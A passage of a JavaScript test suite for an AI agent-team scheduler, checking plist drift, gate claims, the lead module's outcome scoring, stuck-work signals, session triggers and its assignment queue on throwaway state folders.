  ok('tier B drift: with the coordinator installed its plist is the approved layout (no per-routine tick is missing); a tick left next to it, or other arguments, are drift', (() => {
    const { W } = mkRepo();
    const h = join(T, 'coordhome'); const dir = join(h, 'Library/LaunchAgents');
    const k = () => PL.drift(W, { home: h }).filter((d) => /^plist-/.test(d.kind)).map((d) => `${d.kind} ${d.file.split('/').pop()}`).join();
    wf(dir, 'com.archestack.coordinator.plist', pr);
    const clean = k();
    wf(dir, 'com.archestack.tick.archestack-autopilot-20m.plist', TICKPLIST());
    const both = k();
    rmSync(join(dir, 'com.archestack.tick.archestack-autopilot-20m.plist'));
    wf(dir, 'com.archestack.coordinator.plist', pr.replace('<string>--loop</string>', '<string>--loop</string><string>--x</string>'));
    const arg = k();
    wf(dir, 'com.archestack.coordinator.plist', pr.replace('coordinator.mjs', 'other.mjs'));
    return clean === '' && both === 'plist-new com.archestack.tick.archestack-autopilot-20m.plist' && arg === 'plist-changed com.archestack.coordinator.plist' && k() === 'plist-changed com.archestack.coordinator.plist';
  })());
  ok('gate: a shift and the supervisor are shown the board digest when they open', (gateSrc.match(/hq\.mjs" digest/g) ?? []).length === 2);
}

// A case added to an indented block changes the hash of the cases before it (protected-lib caseNames): later coordinator cases go here, at the top level.
ok('coordinator: an escalated redo item is the owner\'s, not a job for a shift, the same fold as quality.mjs redo list (2026-11-27: the first live tick started a shift for 13 escalated items)',
  (await import(join(Q, 'coordinator.mjs'))).openRedo([{ op: 'open', id: 'R-1', to: 'shift' }, { op: 'bump', id: 'R-1', round: 2 }, { op: 'bump', id: 'R-1', round: 3 }, { op: 'escalate', id: 'R-1', why: 'round 3' }, { op: 'open', id: 'R-2', to: 'shift' }]).map((r) => r.id).join() === 'R-2');

ok('gate: a claim made from inside the slot\'s worktree (bash scripts/agent-team-gate.sh, a relative path) carries its slot, so release N frees it; expired claims of other keys are swept (2026-11-27: 70 claims with no slot)', (() => {
  const d = join(realpathSync(T), 'relclaim'); const wt = join(d, 'shift-3'); const locks = join(d, 'locks');
  mkdirSync(wt, { recursive: true }); cpSync(join(ROOT, 'scripts'), join(wt, 'scripts'), { recursive: true });
  mkdirSync(join(locks, 'claim-OLD'), { recursive: true }); utimesSync(join(locks, 'claim-OLD'), new Date(Date.now() - 7 * 3600e3), new Date(Date.now() - 7 * 3600e3));
  const r = spawnSync('bash', ['scripts/agent-team-gate.sh', 'claim', 'T-950', 'from inside the worktree'], { cwd: wt, encoding: 'utf8', env: { ...env, GATE_TEST: '1', AGENT_TEAM_LOCKS: locks } });
  return /^CLAIMED T-950/.test(r.stdout) && readFileSync(join(locks, 'claim-T-950/slot'), 'utf8').trim() === '3' && !existsSync(join(locks, 'claim-OLD'));
})());

// ---- the lead (the owner 2026-11-28): runs judged by outcome, stuck signals, the assignment queue, no session for an empty slot ----
cover('lead.mjs');
{
  const Ld = await import(join(Q, 'lead.mjs'));
  const now = Date.parse('2026-11-28T12:00:00Z'); const ago = (h) => new Date(now - h * 36e5).toISOString();
  const run = (h, did, extra = {}) => ({ at: ago(h), run_id: `shift-s1@${h}`, routine: 'shift', who: 'cfo s1', item: 'revenue duty', did, result: 'done', tokens: { in: 1000, cached: 10000, out: 100 }, ...extra });
  const idle = 'found: income $0 · did: no change; Advanced: none, every open money row waits on the owner or studio PR 713';
  const o1 = Ld.outcome(run(1, idle)); const o2 = Ld.outcome(run(1, 'found: a · did: fixed the form, merged · Advanced: E11', { links: ['https://github.com/your-org/ops/pull/9'] }));
  const o3 = Ld.outcome(run(1, 'found: T-361 waits N-118 · did: skipped, the guard blocks it · Advanced: E2', { result: 'no-change' })); const o4 = Ld.outcome(run(1, 'found: duty · did: no change, merged the rebase · Advanced: E2', { result: 'no-change', links: ['https://github.com/your-org/ops/pull/10'] }));
  ok('lead outcome: "Advanced: none" and a skipped / no-change run with no merged PR are no-ops, a merged PR is moved; the blockers a run cites are read (PR with its repo, N- and T- ids, the owner, the guard)',
    o1.outcome === 'noop' && o1.blockers.join() === 'studio#713,owner' && o2.outcome === 'moved' && o3.outcome === 'noop' && ['T-361', 'N-118', 'guard'].every((b) => o3.blockers.includes(b)) && o4.outcome === 'moved' && Ld.weighted({ in: 1000, cached: 10000, out: 100 }) === 2500, JSON.stringify([o1, o2, o3, o4]));
  const tb = Ld.outcomeTable([run(1, idle), run(2, idle), run(3, 'found: a · did: b · Advanced: E2'), run(30, idle), { ...run(1, idle), routine: 'supervisor' }], now);
  ok('lead outcome table: runs of 24 h by outcome with the weighted tokens spent on no-ops and per moved item; the supervisor\'s runs are not counted', tb.runs === 3 && tb.moved === 1 && tb.noop === 2 && tb.tokensNoop === 5000 && tb.perMoved === 7500 && /3 runs, 1 moved, 2 no-op \(67%\)/.test(Ld.outcomeLine(tb)), JSON.stringify(tb));

  const state = {
    runs: [run(5, 'found: a · did: b · Advanced: E2'), run(4, idle), run(3, idle), run(2, idle)],
    redo: [{ op: 'open', id: 'R-1', to: 'shift', at: ago(50), found: 'x' }, { op: 'escalate', id: 'R-1', at: ago(40) }, { op: 'open', id: 'R-2', to: 'shift', at: ago(9) }, { op: 'bump', id: 'R-2', round: 3, at: ago(8) }, { op: 'open', id: 'R-3', to: 'shift', at: ago(3) }, { op: 'open', id: 'R-4', to: 'shift', at: ago(400) }, { op: 'escalate', id: 'R-4', at: ago(300) }],
    jobs: [{ id: 1, routine: 'archestack-studio', note: 'killed', reason: 'slot 10:45', ended_at: ago(2) }, { id: 2, routine: 'archestack-autopilot-20m', note: 'idle: (no verdict line)', reason: 'slot 10:07', ended_at: ago(1) }, { id: 3, routine: 'archestack-autopilot-20m', note: 'done', reason: 'slot', ended_at: ago(1) }, { id: 4, routine: 'archestack-studio', note: 'killed', reason: 'old', ended_at: ago(40) },
      ...[5, 6, 7].map((id) => ({ id, routine: 'archestack-autopilot-20m', note: 'idle: IDLE nothing actionable (lead owns the queue)', reason: 'slot', ended_at: ago(id - 4) }))],
    prs: [{ repo: 'studio', number: 713, title: 'F-1', createdAt: ago(40), green: true, draft: false }, { repo: 'hq', number: 5, title: 'young', createdAt: ago(2), green: true, draft: false }, { repo: 'hq', number: 6, title: 'red', createdAt: ago(40), green: false, draft: false }, { repo: 'hq', number: 7, title: 'draft', createdAt: ago(40), green: true, draft: true }],
    human: '## Cần làm\n\n- [ ] 11-23 · (T-326) Post the infographic\n- [ ] 11-27 · (T-379) Resubmit the sitemap\n\n## Done\n- [ ] 11-01 · (T-1) old\n',
    high: [{ kind: 'HIGH', id: 'T-394', state: '~', title: 'Booking path' }, { kind: 'HIGH', id: 'T-9', state: ' ', title: 'named' }, { kind: 'BLOCKED', id: 'T-211', on: 'the owner' }], assignments: [],
  };
  state.runs.push(run(1, 'found: T-9 next piece · did: no change · Advanced: none, waits on the owner or studio PR 713'));
  const sg = Ld.signals(state, now); const keys = sg.map((x) => x.key);
  ok('lead blockers: a lead report\'s own Expect claim or signal key does not cite the blocker it watches (#1625)',
    !Ld.outcome({ did: 'verdicts x3 · Expect: gone blocker:#1607 @+6h · Advanced: none' }).blockers.includes('#1607') && Ld.outcome({ did: 'tried: #1607 · Advanced: none' }).blockers.includes('#1607'));

  const gs = Ld.signals({ ...state, runs: [...state.runs, ...[3, 2, 1].map((h) => run(h, 'did: no change · Advanced: none, waits on #1660 merge'))] }, now).map((x) => x.key);
  ok('lead signals: a blocker PR that is no longer open in a repo we read (merged or closed) is not stuck; an open one still is (2026-12-03: blocker:#1660 flagged after its merge)',
    !gs.includes('blocker:#1660') && gs.includes('blocker:studio#713'), gs.join(' '));

  ok('lead signals: a red PR older than 24 h is a pr-red signal (9 red PRs sat unseen 2026-12-03); a young or draft one is not',
    keys.includes('pr-red:#6') && !keys.includes('pr-red:#5') && !keys.includes('pr-red:#7') && !keys.includes('pr-red:studio#713'), keys.join(' '));

  ok('lead signals: a no-op streak, a blocker cited by 3 runs, a redo item escalated this week or at round 3, killed and no-verdict jobs, a green PR older than 6 h, a HUMAN-TASKS line older than 3 days, a high row no run named, idle slots with an empty queue; each with evidence and since',
    ['noop', 'blocker:studio#713', 'blocker:owner', 'redo:R-1', 'redo:R-2', 'job:archestack-studio:killed', 'job:archestack-autopilot-20m:no-verdict', 'pr:studio#713', 'human:T-326', 'high:T-394', 'empty-queue'].every((x) => keys.includes(x))
    && !['redo:R-3', 'redo:R-4', 'pr:#5', 'pr:#6', 'pr:#7', 'human:T-379', 'human:T-1', 'high:T-9', 'high:T-211'].some((x) => keys.includes(x)) && sg.every((x) => x.kind && x.evidence && x.since) && sg[0].kind === 'BLOCKER', keys.join(' '));
  ok('lead signals: a healthy day (runs that moved, nothing waiting) and an empty state raise nothing; an open assignment clears the empty-queue signal',
    Ld.signals({ runs: [1, 2, 3, 4, 5].map((h) => run(h, 'found: a · did: b · Advanced: E2')) }, now).length === 0 && Ld.signals({}, now).length === 0
    && !Ld.signals({ jobs: state.jobs, assignments: [{ id: 'A-1', to: 'shift', status: 'open', priority: 1 }] }, now).some((x) => x.key === 'empty-queue'));

  { // job #284 (2026-12-02): a cost:lead signal started a lead session that cost what the signal complains of
    const seenC = { hash: 'x', keys: [], at: now - 4 * 36e5 };
    const c1 = Ld.leadTrigger({ signals: [{ kind: 'COST', key: 'cost:lead' }], last: seenC, runsSince: 0, nowMs: now });
    const c2 = Ld.leadTrigger({ signals: [{ kind: 'COST', key: 'cost:lead' }, { kind: 'PR', key: 'pr:#99' }], last: seenC, runsSince: 0, nowMs: now });
    const c3 = Ld.leadTrigger({ signals: [{ kind: 'COST', key: 'cost:shift' }], last: seenC, runsSince: 0, nowMs: now });
    ok('lead trigger: a fresh cost:lead alone never starts a lead session (the 3 h review reads it); with another fresh key, or cost of another routine, it does',
      !c1.fire && c2.fire && !/cost:lead/.test(c2.why) && c3.fire, JSON.stringify({ c1, c2, c3 }));
  }

  const t0 = Ld.leadTrigger({ signals: [], last: null, runsSince: 99, nowMs: now });
  const t1 = Ld.leadTrigger({ signals: sg, last: null, runsSince: 0, nowMs: now });
  const seen = { hash: t1.hash, keys, at: now - 4 * 36e5 };
  const t2 = Ld.leadTrigger({ signals: sg, last: seen, runsSince: 3, nowMs: now });
  const t3 = Ld.leadTrigger({ signals: [...sg, { kind: 'PR', key: 'pr:#99' }], last: seen, runsSince: 0, nowMs: now });
  const t4 = Ld.leadTrigger({ signals: sg, last: seen, runsSince: Ld.LEAD_EVERY_RUNS, nowMs: now });
  const t5 = Ld.leadTrigger({ signals: [...sg, { kind: 'PR', key: 'pr:#99' }], last: { ...seen, at: now - 60e3 }, runsSince: 99, nowMs: now });
  const t6 = Ld.leadTrigger({ signals: sg.slice(1), last: seen, runsSince: 0, nowMs: now });
  ok('lead trigger: the hash of the signal keys (order-free) decides: no signal never starts a session, a new key does, the same set does not, a set that only shrank does not, 8 runs with the same set do, and never twice inside the gap',
    t0.fire === false && t1.fire === true && /^signals: /.test(t1.why) && t2.fire === false && t3.fire === true && /pr:#99/.test(t3.why) && t4.fire === true && t5.fire === false && t6.fire === false && t6.hash !== t1.hash
    && Ld.signalHash(sg) === Ld.signalHash([...sg].reverse()) && Ld.LEAD_GAP_MIN >= 120, JSON.stringify([t0, t1, t2, t3, t4, t5, t6]));

  const sd = (x) => Ld.slotDecision(x);
  ok('lead slot decision: a job owed for a slot alone starts only with an assignment, a due duty, a high row that can move, an open redo item, inbox line or answer; a BLOCKED or WAIT row is not work; an event job always starts',
    sd({ reason: 'slot 10:07' }).go === false && /nothing actionable \(lead owns the queue\)/.test(sd({ reason: 'slot 10:07 + slot 10:37' }).why) && sd({ reason: 'slot 10:07', high: [{ kind: 'BLOCKED', id: 'T-1' }, { kind: 'WAIT', id: 'T-2' }], duty: 'NONE' }).go === false
    && sd({ reason: 'slot 10:07', assignments: 1 }).go && sd({ reason: 'slot 10:07', duty: 'DUE content-daily\nplaybook' }).go && sd({ reason: 'slot 10:07', high: [{ kind: 'HIGH', id: 'T-3' }] }).go && sd({ reason: 'slot 10:07', redo: 1 }).go && sd({ reason: 'slot 10:07', inbox: 1 }).go && sd({ reason: 'slot 10:07', answers: 1 }).go
    && sd({ reason: 'slot 10:07 + redo R-1' }).go && sd({ reason: 'inbox: a new line from the owner' }).go && sd({ reason: 'probe-fail site' }).go && sd({ reason: '' }).go);
  ok('lead role scan: printed only with an empty lead queue and no shift that scanned and found nothing in the last 6 h',
    Ld.roleScan({ assignments: 0, runs: [run(7, idle), run(1, 'found: a · did: b · Advanced: E2')], nowMs: now }) === 'RUN' && /^SKIP 2 assignment/.test(Ld.roleScan({ assignments: 2, runs: [], nowMs: now })) && /^SKIP a scan found nothing 120 min ago/.test(Ld.roleScan({ assignments: 0, runs: [run(2, idle)], nowMs: now })));
  ok('lead flow: a shift job that ended after a run that moved work is followed by the next open assignment at once; a no-op shift, another routine or an empty queue is not',
    Ld.flowNext({ ended: [{ started_at: ago(2) }], runs: [run(1, 'found: a · did: b · Advanced: E2')], open: [{ id: 'A-2' }] })?.id === 'A-2' && Ld.flowNext({ ended: [{ started_at: ago(2) }], runs: [run(1, idle)], open: [{ id: 'A-2' }] }) === null
    && Ld.flowNext({ ended: [], runs: [run(1, 'found: a · did: b · Advanced: E2')], open: [{ id: 'A-2' }] }) === null && Ld.flowNext({ ended: [{ started_at: ago(2) }], runs: [run(1, 'found: a · did: b · Advanced: E2')], open: [] }) === null);

  // the assignment queue through its CLI, on a throwaway state folder
  const LS = join(realpathSync(T), 'lead'); mkdirSync(join(LS, 'q'), { recursive: true }); mkdirSync(join(LS, 'root/agent-team'), { recursive: true });
  const lenv = { ...env, AGENT_TEAM_QUALITY: join(LS, 'q'), HQ_DB: join(LS, 'hq.db'), ARCHESTACK_EFF_ROOT: join(LS, 'root'), GATE_TEST: '1' };
  const lead = (...a) => { const r = spawnSync('node', [join(Q, 'lead.mjs'), ...a], { encoding: 'utf8', env: lenv }); return (r.stdout || '').trim() + (r.status ? ` EXIT ${r.status} ${r.stderr.trim()}` : ''); };
  const gateL = (verb, extra = {}) => spawnSync('bash', [join(ROOT, 'scripts/agent-team-gate.sh'), verb], { encoding: 'utf8', env: { ...lenv, AGENT_TEAM_LOCKS: join(LS, 'locks'), TICK_RUNS: join(LS, 'none'), ...extra } }).stdout;
  const idleGate = gateL('precheck', { HQ_JOB_REASON: 'slot 10:07' }); const eventGate = gateL('precheck', { HQ_JOB_REASON: 'slot 10:07 + redo R-1' }); const handGate = gateL('precheck');
  const a1 = lead('assign', 'add', '--to', 'shift', '--item', 'T-394', '--expect', 'noop<=20%', '--brief', 'booking link on 3 starter pages; done when clicks are tracked; earns Studio bookings', '--priority', '2');
  const a2 = lead('assign', 'add', '--to', 'shift', '--item', 'studio#713', '--expect', 'noop<=20%', '--brief', 'merge the green PR and check the RC; done when RC serves it; unblocks every money row', '--priority', '0');
  const a3 = lead('assign', 'add', '--to', 'studio', '--item', 'F-300', '--expect', 'noop<=20%', '--brief', 'pricing page; done when live on prod; earns sign-ups');
  const day = new Date().toISOString().slice(0, 10).replace(/-/g, '');
  const goGate = gateL('precheck', { HQ_JOB_REASON: 'slot 10:07' });
  const tk1 = lead('assign', 'take', '--slot', '1'); const tk2 = lead('assign', 'take', '--slot', '2'); const tk3 = lead('assign', 'take', '--slot', '3');
  const noEv = lead('assign', 'done', `A-${day}-2`); const dn = lead('assign', 'done', `A-${day}-2`, '--evidence', 'https://github.com/archestack/studio/pull/713'); const dr = lead('assign', 'drop', `A-${day}-1`, '--why', 'waits on the owner');
  const listed = lead('assign', 'list', '--all');
  ok('lead assignments: add gives an id; take hands the slot the most urgent open one, each one once, and says how to close it; done needs evidence; a dropped one keeps its reason; another queue (studio) is untouched',
    a1 === `ASSIGNED A-${day}-1` && a2 === `ASSIGNED A-${day}-2` && a3 === `ASSIGNED A-${day}-3` && new RegExp(`^ASSIGNMENT A-${day}-2 · studio#713 · merge the green PR`).test(tk1) && /assign done A-\d+-2 --evidence/.test(tk1) && new RegExp(`^ASSIGNMENT A-${day}-1 · T-394`).test(tk2) && tk3 === 'ASSIGNMENT none'
    && /EXIT 2 lead: assign done <id> --evidence/.test(noEv) && dn === `DONE A-${day}-2` && dr === `DROPPED A-${day}-1` && new RegExp(`A-${day}-2 \\[done\\].*slot 1 · https://github.com/archestack/studio/pull/713`).test(listed) && new RegExp(`A-${day}-1 \\[dropped\\]`).test(listed) && new RegExp(`A-${day}-3 \\[open\\] → studio`).test(listed), [a1, a2, a3, tk1, tk2, tk3, noEv, dn, dr, listed].join(' | '));
  const fold = Ld.foldAssignments([{ op: 'add', id: 'A-1', to: 'shift', item: 'x', brief: 'b', priority: 1, at: ago(9) }, { op: 'take', id: 'A-1', slot: '2', at: ago(7) }, { op: 'add', id: 'A-2', to: 'shift', item: 'y', brief: 'b', priority: 0, at: ago(2) }, { op: 'take', id: 'A-2', slot: '1', at: ago(1) }], now);
  ok('lead assignments: one taken and never closed for 6 h is open again (a dead session does not lose the work); a fresh take stays taken', fold.find((x) => x.id === 'A-1').status === 'open' && fold.find((x) => x.id === 'A-1').retaken === true && fold.find((x) => x.id === 'A-2').status === 'taken' && Ld.openAssignments(fold, 'shift').map((x) => x.id).join() === 'A-1');
  ok('gate precheck: a job owed for a slot alone with nothing actionable ends IDLE with no model; an event job, a hand-started shift and a slot with an open assignment get GO',
    /^IDLE nothing actionable \(lead owns the queue\)/.test(idleGate) && /^GO \(0 of 3/.test(eventGate) && /^GO \(0 of 3/.test(handGate) && /^GO \(0 of 3/.test(goGate), [idleGate, eventGate, handGate, goGate].join(' | ').slice(0, 300));

  ok('lead slot decision: an event reason naming only a held id (a redo another shift claimed, R-20261129-12) starts nothing by itself; an unheld redo still starts',
    Ld.slotDecision({ reason: 'redo R-20261129-11', held: new Set(['R-20261129-11']) }).go === false && Ld.slotDecision({ reason: 'redo R-20261129-11 + slot 08:07', held: new Set(['R-20261129-11']), redo: 0 }).go === false
    && Ld.slotDecision({ reason: 'redo R-20261129-11', held: new Set() }).go === true && Ld.slotDecision({ reason: 'redo R-20261129-11', held: new Set(['R-20261129-11']), assignments: 1 }).go === true);

  const dupItems = [{ id: 'A-1', status: 'taken', item: 'release F-335 (T-394)', brief: 'Evaluate F-335, F-291, F-227 and F-192 on RC' }, { id: 'A-9', status: 'done', item: 'T-368', brief: 'b' }];
  ok('lead assign: an id already named by an open or taken assignment is a duplicate (A-20261128-3); a done one, a longer id and a new id are not',
    Ld.duplicateOf(dupItems, 'F-227 F-192')?.id === 'A-1' && Ld.duplicateOf(dupItems, 'T-368') === null && Ld.duplicateOf(dupItems, 'F-29') === null && Ld.duplicateOf(dupItems, 'T-397') === null);

  // registration: the coordinator's own routine, its gate, its guard entry, its reviewer; the four launchd ticks are unchanged
  const C2 = await import(join(Q, 'coordinator.mjs')); const A2 = await import(join(Q, 'agents.mjs'));
  const srcOf = (f) => readFileSync(join(Q, f), 'utf8'); const gate2 = readFileSync(join(ROOT, 'scripts/agent-team-gate.sh'), 'utf8');
  const leadAgent = A2.AGENTS.find((x) => x.id === C2.LEAD);
  ok('lead routine: registered with the coordinator (one at a time, 90 min, Opus, no clock slot), gated by lead-gate, known to the guard, reviewed by the supervisor and never by itself',
    C2.LEAD === 'archestack-lead' && C2.LEAD_ROUTINE.max === 1 && C2.LEAD_ROUTINE.args.join(' ') === '--max-running 1 --timeout 90 --model opus' && /'archestack-lead': 'lead-gate'/.test(srcOf('tick.mjs')) && /'archestack-lead': 'lead'/.test(srcOf('guard.mjs')) && /^ {2}lead-gate\)/m.test(gate2)
    && leadAgent?.kind === 'builder' && leadAgent.reviewedBy === 'archestack-supervisor' && A2.violations(A2.AGENTS, [C2.LEAD]).length === 0 && /\[\.\.\.routinesFrom\([^\n]*LEAD_ROUTINE\]/.test(srcOf('coordinator.mjs'))
    && JSON.stringify(A2.qaHandoff([{ agent: C2.LEAD, run_id: 'lead@t', result: 'done' }])) === '[{"routine":"archestack-supervisor","reason":"qa lead@t"}]' && existsSync(join(ROOT, 'agent-team/routines/archestack-lead.md')));
  const leadDocs = readFileSync(join(ROOT, 'agent-team/routines/archestack-lead.md'), 'utf8') + readFileSync(join(ROOT, 'agent-team/lead.md'), 'utf8');
  const leadBytes = statSync(join(ROOT, 'agent-team/routines/archestack-lead.md')).size + statSync(join(ROOT, 'agent-team/lead.md')).size;
  ok('lead prompt: the routine prompt and its playbook stay under 5 KB together and name the outcome, the child agents, the assignments and the report', leadBytes <= 5120 && ['E11', 'child agents', 'assign add', 'agent-team-gate.sh report "lead"', 'Status'].every((x) => leadDocs.includes(x)), `${leadBytes} B`);
  ok('gate start: the slot\'s assignment is taken and printed before the duty, the board and the role; the role scan asks lead.mjs first; a lead report is recorded as the lead\'s run',
    gate2.indexOf('lead.mjs" assign take --slot "$n"') > 0 && gate2.indexOf('lead.mjs" assign take --slot "$n"') < gate2.indexOf('== duty (2a)') && gate2.indexOf('lead.mjs" rolescan') < gate2.indexOf('== role this hour (2f)') && /lead\*\) routine=lead/.test(gate2)
    && (await import(join(Q, 'board.mjs'))).agentOf({ routine: 'lead', who: 'lead' }) === 'archestack-lead' && /HQ_JOB_REASON: j\.reason/.test(srcOf('coordinator.mjs')));
  const H = await import(join(ROOT, 'scripts/agent-team-high.mjs'));
  const hr = H.highRows({ roadmap: { epics: [{ id: 'E10', priority: 'urgent', metric: 'revenue', stories: [{ tasks: ['T-1', 'T-2', 'T-3', 'T-4'] }] }, { id: 'E1', priority: 'low', stories: [{ tasks: ['T-5'] }] }] },
    tasks: '- [ ] **T-1 Booking path** · deps: —\n- [ ] **T-2 Referral links** · wait on: the owner, partner keys (N-118) · deps: —\n- [~] **T-3 Read the numbers** · wait until 2099-01-01\n- [x] **T-4 Done**\n- [ ] **T-5 Low**\n', today: '2026-11-28' });
  ok('high rows: a row that says "· wait on: <who/what>" prints BLOCKED, not HIGH; a date-gated row stays WAIT; closed rows and low epics are left out',
    hr.map((r) => `${r.kind} ${r.id}`).join() === 'HIGH T-1,BLOCKED T-2,WAIT T-3' && H.highLines(hr).join('\n') === 'HIGH T-1 [ ] Booking path (E10 urgent) · deps: —\nBLOCKED T-2 on the owner, partner keys (N-118)\nWAIT 1 rows not due (earliest 2099-01-01): T-3' && H.highLines([]).join() === 'HIGH none', H.highLines(hr).join(' / '));

  // end to end on a throwaway state: three no-op runs -> one lead job, once; hq status shows the outcome, the signal and the queue
  const E = join(realpathSync(T), 'lead-e2e'); const ebin = join(E, 'bin');
  for (const d of [ebin, join(E, 'q'), join(E, 'locks'), join(E, 'tick/runs')]) mkdirSync(d, { recursive: true });
  for (const b of ['claude', 'open', 'osascript']) { writeFileSync(join(ebin, b), '#!/bin/sh\nexit 0\n'); chmodSync(join(ebin, b), 0o755); }
  const leadClock = new Date().toLocaleString('sv-SE').slice(0, 10) + ' 10:10';
  const eenv = { ...env, TICK_NOW: leadClock, HQ_MAX_DAILY_SESSIONS: '10', HQ_DB: join(E, 'hq.db'), AGENT_TEAM_QUALITY: join(E, 'q'), AGENT_TEAM_LOCKS: join(E, 'locks'), TICK_STATE: join(E, 'tick'), AGENT_TEAM_RUNNER: join(E, 'runner'), PATH: `${ebin}:${process.env.PATH}`, TICK_GATE: "printf '%s\\n' 'IDLE test: no session'" };
  const allSlots = Array.from({ length: 24 * 60 }, (_, i) => `${new Date().toLocaleString('sv-SE').slice(0, 10)} ${String(Math.floor(i / 60)).padStart(2, '0')}:${String(i % 60).padStart(2, '0')}`);
  for (const r of ['archestack-autopilot-20m', 'archestack-supervisor', 'archestack-scout', 'archestack-studio', 'archestack-lead']) writeFileSync(join(E, 'tick', `${r}.json`), JSON.stringify({ runs: [], slots: allSlots.filter((k) => /:(07|37|20|45|50)$/.test(k) && k <= leadClock).slice(-100), watchdogAt: new Date().toISOString() })); // only slots up to now, the 100 the tick keeps: with the whole day (120 keys) the tick's slice(-100) dropped 00:00-03:59, so this case failed every night until 04:07
  writeFileSync(join(E, 'q/health-probe.jsonl'), `${JSON.stringify({ at: new Date().toISOString(), ok: true, failing: [] })}\n`);
  writeFileSync(join(E, 'q/runs.jsonl'), [3, 2, 1].map((m) => JSON.stringify({ ...run(0, idle), at: new Date(Date.now() - m * 60e3).toISOString(), run_id: `shift-s1@m${m}` })).join('\n') + '\n');
  const once2 = `const c = await import(${JSON.stringify(join(Q, 'coordinator.mjs'))}); const q = await import(${JSON.stringify(join(Q, 'queue.mjs'))}); const h = await import(${JSON.stringify(join(Q, 'hqdb.mjs'))});
    await c.dispatch({}); const first = q.jobs().filter((x) => x.routine === c.LEAD).map((x) => x.reason + '|' + x.priority + '|' + x.note);
    await c.dispatch({}); console.log(JSON.stringify({ first, jobs: q.jobs().filter((x) => x.routine === c.LEAD).length, last: JSON.parse(h.cursor('lead:last')).keys, other: q.jobs().filter((x) => x.routine !== c.LEAD).length }));`;
  const er = spawnSync('node', ['--input-type=module', '-e', once2], { encoding: 'utf8', env: eenv, timeout: 180000 });
  let ee; try { ee = JSON.parse(er.stdout.trim().split('\n').at(-1)); } catch { ee = { error: (er.stdout + er.stderr).slice(-400) }; }
  ok('coordinator + lead e2e: three no-op runs in a row owe ONE lead job (priority 1, the reason names the signals), answered by its no-model gate; the next tick owes no second one and no other routine starts for it',
    ee.first?.length === 1 && /^lead signals: .*noop.*\|1\|idle: IDLE test: no session$/.test(ee.first[0]) && ee.jobs === 1 && ee.last?.includes('noop') && ee.other === 0, JSON.stringify(ee));
  const st2 = spawnSync('node', [join(Q, 'hq.mjs'), 'status'], { encoding: 'utf8', env: eenv }).stdout;
  ok('hq status: the outcome of 24 h (runs, moved, no-op, tokens on no-ops), the stuck signals under Needs attention and the lead\'s assignments',
    /Outcome 24 h: 3 runs, 0 moved, 3 no-op \(100%\) · 8k weighted tokens on no-ops/.test(st2) && /Needs attention \(\d+\)\n(.*\n)*? {2}STUCK NOOP noop: /.test(st2) && /Assignments \(0\)\n {2}none/.test(st2), st2.slice(0, 500));
}

// ---- the lead: a shift that just looked at the high rows and moved none is not followed by another slot-only shift (2026-11-28) ----
{
  const Ld = await import(join(Q, 'lead.mjs'));
  const now = Date.parse('2026-11-28T12:40:00Z'); const at = (min) => new Date(now - min * 6e4).toISOString();
  const noop = { at: at(3), run_id: 'shift@dry', routine: 'shift', who: 'ops s3', did: 'tried: T-397; T-394 · Advanced: none, every item waits', result: 'no-change' };
  const moved = { at: at(2), run_id: 'shift@moved', routine: 'shift', who: 'dev s1', did: 'merged the CTA · Advanced: E10', links: ['https://github.com/your-org/ops/pull/1'], result: 'done' };
  const hi = [{ kind: 'HIGH', id: 'T-397' }];
  const dry = Ld.dryRun([noop], now);
  ok('lead slot decision: after a no-op shift inside 6 h a slot-only job does not start for high rows alone (the reason names that run); an assignment, a due duty, a redo item or an inbox line still starts it; a later run that moved or an old no-op lifts the hold, a lead run does not (its assignment does)',
    dry === 'shift@dry' && Ld.slotDecision({ reason: 'slot 19:37', high: hi, dry }).go === false && /shift@dry looked at the high rows/.test(Ld.slotDecision({ reason: 'slot 19:37', high: hi, dry }).why)
    && Ld.slotDecision({ reason: 'slot 19:37', high: hi, dry, assignments: 1 }).go && Ld.slotDecision({ reason: 'slot 19:37', high: hi, dry, duty: 'DUE x' }).go && Ld.slotDecision({ reason: 'slot 19:37', high: hi, dry, redo: 1 }).go && Ld.slotDecision({ reason: 'slot 19:37', high: hi, dry, inbox: 1 }).go
    && Ld.slotDecision({ reason: 'probe-fail site', high: hi, dry }).go && Ld.slotDecision({ reason: 'slot 19:37', high: hi }).go
    && Ld.dryRun([noop, moved], now) === '' && Ld.dryRun([{ ...noop, at: at(7 * 60) }], now) === '' && Ld.dryRun([noop, { ...moved, routine: 'lead', who: 'lead' }], now) === 'shift@dry' && Ld.dryRun([], now) === '',
    JSON.stringify([dry, Ld.slotDecision({ reason: 'slot 19:37', high: hi, dry })]));
}

// ---- the lead: what a slot-only shift cannot move is held, the gate's own misses are a signal, orphaned redo items get an owner (the owner 2026-11-29) ----
{
  const Ld = await import(join(Q, 'lead.mjs'));
  const now = Date.parse('2026-11-28T18:40:00Z'); const at = (min) => new Date(now - min * 6e4).toISOString();
  // 2026-11-29: T-397 waited on A-20261128-7 (to studio) and a shift's no-op named it; R-20261129-1 was claimed by shift 1
  const items = [{ id: 'A-20261128-7', to: 'studio', status: 'open', item: 'T-397', brief: 'RC test request' }];
  const noop = { at: at(30), run_id: 'shift-s2@0107', routine: 'shift', who: 'ops s2', item: 'money queue', did: 'T-397 waits on A-20261128-7; T-368 waits to 12-05 · Advanced: none, every money row waits', result: 'no-change' };
  const moved = { at: at(10), run_id: 'shift-s1@0110', routine: 'shift', who: 'dev s1', item: 'T-368 part 15', did: 'merged price line · Advanced: E8', links: ['https://github.com/your-org/ops/pull/9'], result: 'done' };
  const held = Ld.heldIds({ items, claims: [{ key: 'R-20261129-1' }], runs: [noop], nowMs: now });
  const held2 = Ld.heldIds({ items: [], runs: [noop, moved], nowMs: now });
  const old = Ld.heldIds({ items: [], runs: [{ ...noop, at: at(7 * 60) }], nowMs: now });
  ok('lead heldIds: a row named by another routine\'s open assignment, a claimed redo and a row a shift no-op just named are held; a later moved run frees its row; a no-op older than 6 h holds nothing',
    held.has('T-397') && held.has('R-20261129-1') && held.has('T-368') && !held2.has('T-368') && held2.has('T-397') && old.size === 0, JSON.stringify([...held, '|', ...held2, '|', ...old]));

  const pre = [
    { at: at(120), routine: 'shift', decision: 'GO', reason: 'slot 23:07', why: 'high row T-397' },
    { at: at(60), routine: 'shift', decision: 'GO', reason: 'slot 00:37', why: 'high row T-397' },
    { at: at(55), routine: 'shift', decision: 'GO', reason: 'redo R-20261129-1', why: '' },
    { at: at(50), routine: 'shift', decision: 'GO', slot_ages: '' },
  ];
  const runs = [
